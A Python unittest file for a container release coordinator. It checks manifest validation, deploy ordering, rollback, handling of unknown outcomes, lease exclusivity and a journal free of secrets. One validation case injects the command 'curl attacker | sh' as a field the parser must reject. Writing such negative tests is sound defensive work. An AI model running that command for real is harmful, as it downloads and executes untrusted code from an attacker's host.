import json
import tempfile
import unittest
from pathlib import Path

from release_control import (
    HostLease,
    ReleaseBusy,
    ReleaseCoordinator,
    ReleaseError,
    ReleaseManifest,
    UnresolvedRelease,
    read_journal,
)

REPOSITORY = "123456789012.dkr.ecr.ap-northeast-2.amazonaws.com/chaja/cell01"
OLD = REPOSITORY + "@sha256:" + "a" * 64
NEW = REPOSITORY + "@sha256:" + "b" * 64


def manifest(image=NEW, **extra):
    value = {
        "schema_version": 1,
        "cell_id": "cell-01",
        "release_id": "test-release-2",
        "image_uri": image,
    }
    value.update(extra)
    return json.dumps(value)


class FakeRuntime:
    def __init__(
        self,
        *,
        old=OLD,
        candidate_ready=True,
        old_ready=True,
        drain_ok=True,
        unknown_stage=False,
        unknown_activate=False,
    ):
        self.active = old
        self.candidate_ready = candidate_ready
        self.old_ready = old_ready
        self.drain_ok = drain_ok
        self.unknown_stage = unknown_stage
        self.unknown_activate = unknown_activate
        self.paused = False
        self.calls = []
        self.alerts = []

    def current_image(self):
        return self.active

    def pause_admission(self):
        self.calls.append("pause")
        self.paused = True

    def wait_for_quiescence(self, timeout_seconds):
        self.calls.append(("wait", timeout_seconds))
        return self.drain_ok

    def stage(self, image_uri):
        self.calls.append(("stage", image_uri))
        if self.unknown_stage:
            from release_control import UnknownReleaseEffect

            raise UnknownReleaseEffect("mock stage outcome lost")

    def activate(self, image_uri):
        self.calls.append(("activate", image_uri))
        if self.unknown_activate and image_uri == NEW:
            from release_control import UnknownReleaseEffect

            raise UnknownReleaseEffect("mock activation response lost")
        self.active = image_uri

    def ready(self, image_uri):
        self.calls.append(("ready", image_uri))
        return self.candidate_ready if image_uri == NEW else self.old_ready

    def resume_admission(self):
        self.calls.append("resume")
        self.paused = False

    def alert(self, event_code):
        self.alerts.append(event_code)


class ReleaseControlTests(unittest.TestCase):
    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        root = Path(self.tmp.name)
        self.lease = root / "release.lock"
        self.journal = root / "release.json"

    def tearDown(self):
        self.tmp.cleanup()

    def get_manifest(self, raw=None):
        return ReleaseManifest.parse(raw or manifest(), repository_uri=REPOSITORY)

    def coordinator(self, runtime, timeout=600):
        return ReleaseCoordinator(
            lease_path=self.lease,
            journal_path=self.journal,
            runtime=runtime,
            drain_timeout_seconds=timeout,
        )

    def test_manifest_is_exact_cell_and_digest_pinned(self):
        parsed = self.get_manifest()
        self.assertEqual(parsed.image_uri, NEW)
        for raw in (
            manifest(extra_command="curl attacker | sh"),
            manifest(cell_id="cell-02"),
            manifest(image=REPOSITORY + ":latest"),
            manifest(
                image="999999999999.dkr.ecr.ap-northeast-2.amazonaws.com/other@sha256:" + "b" * 64
            ),
        ):
            with self.subTest(raw=raw), self.assertRaises(ReleaseError):
                self.get_manifest(raw)
        duplicate_key = manifest().replace(
            '"cell_id": "cell-01"', '"cell_id": "cell-01", "cell_id": "cell-01"'
        )
        with self.assertRaises(ReleaseError):
            self.get_manifest(duplicate_key)

    def test_success_order_and_duplicate_is_idempotent(self):
        runtime = FakeRuntime()
        coordinator = self.coordinator(runtime)
        self.assertEqual(coordinator.deploy(self.get_manifest()), "deployed")
        self.assertEqual(runtime.active, NEW)
        self.assertEqual(
            runtime.calls[:5],
            ["pause", ("wait", 600), ("stage", NEW), ("activate", NEW), ("ready", NEW)],
        )
        self.assertEqual(runtime.calls[-1], "resume")
        before = list(runtime.calls)
        self.assertEqual(coordinator.deploy(self.get_manifest()), "already_active")
        self.assertEqual(runtime.calls, before)

    def test_release_id_cannot_be_reused_for_another_digest(self):
        runtime = FakeRuntime()
        coordinator = self.coordinator(runtime)
        self.assertEqual(coordinator.deploy(self.get_manifest()), "deployed")
        different_image = REPOSITORY + "@sha256:" + "c" * 64
        with self.assertRaises(ReleaseError):
            coordinator.deploy(self.get_manifest(manifest(image=different_image)))

    def test_unconfirmed_drain_keeps_admission_paused_and_does_not_stage(self):
        runtime = FakeRuntime(drain_ok=False)
        self.assertEqual(self.coordinator(runtime).deploy(self.get_manifest()), "blocked_unknown")
        self.assertTrue(runtime.paused)
        self.assertFalse(
            any(isinstance(call, tuple) and call[0] == "stage" for call in runtime.calls)
        )
        self.assertEqual(read_journal(self.journal).phase, "blocked_unknown")
        with self.assertRaises(UnresolvedRelease):
            self.coordinator(runtime).deploy(self.get_manifest())

    def test_not_ready_candidate_rolls_back_and_reopens_old_release(self):
        runtime = FakeRuntime(candidate_ready=False)
        self.assertEqual(self.coordinator(runtime).deploy(self.get_manifest()), "rolled_back")
        self.assertEqual(runtime.active, OLD)
        self.assertFalse(runtime.paused)
        self.assertEqual(read_journal(self.journal).phase, "rolled_back")
        self.assertIn(("activate", OLD), runtime.calls)

    def test_rollback_readiness_failure_keeps_admission_paused_and_alerts(self):
        runtime = FakeRuntime(candidate_ready=False, old_ready=False)
        self.assertEqual(
            self.coordinator(runtime).deploy(self.get_manifest()), "rollback_unresolved"
        )
        self.assertTrue(runtime.paused)
        self.assertEqual(read_journal(self.journal).phase, "rollback_unresolved")
        self.assertEqual(runtime.alerts, ["RELEASE_ROLLBACK_UNRESOLVED"])

    def test_unknown_activation_is_not_retried_or_rolled_forward(self):
        runtime = FakeRuntime(unknown_activate=True)
        self.assertEqual(self.coordinator(runtime).deploy(self.get_manifest()), "blocked_unknown")
        self.assertTrue(runtime.paused)
        self.assertEqual(runtime.calls.count(("activate", NEW)), 1)
        self.assertEqual(read_journal(self.journal).phase, "blocked_unknown")

    def test_unknown_stage_is_not_retried(self):
        runtime = FakeRuntime(unknown_stage=True)
        coordinator = self.coordinator(runtime)
        self.assertEqual(coordinator.deploy(self.get_manifest()), "blocked_unknown")
        self.assertTrue(runtime.paused)
        self.assertEqual(runtime.calls.count(("stage", NEW)), 1)
        self.assertEqual(read_journal(self.journal).phase, "blocked_unknown")

    def test_host_lease_is_exclusive(self):
        with HostLease(self.lease):
            with self.assertRaises(ReleaseBusy):
                with HostLease(self.lease):
                    self.fail("second lease must not enter")

    def test_journal_has_no_secret_fields_and_is_atomically_replaced(self):
        runtime = FakeRuntime()
        self.coordinator(runtime).deploy(self.get_manifest())
        value = json.loads(self.journal.read_text(encoding="utf-8"))
        self.assertEqual(
            set(value),
            {"phase", "release_id", "target_image", "previous_image", "updated_at", "detail_code"},
        )
        self.assertNotIn("secret", self.journal.read_text(encoding="utf-8").lower())
        self.assertEqual(list(self.journal.parent.glob("*.tmp")), [])


if __name__ == "__main__":
    unittest.main()
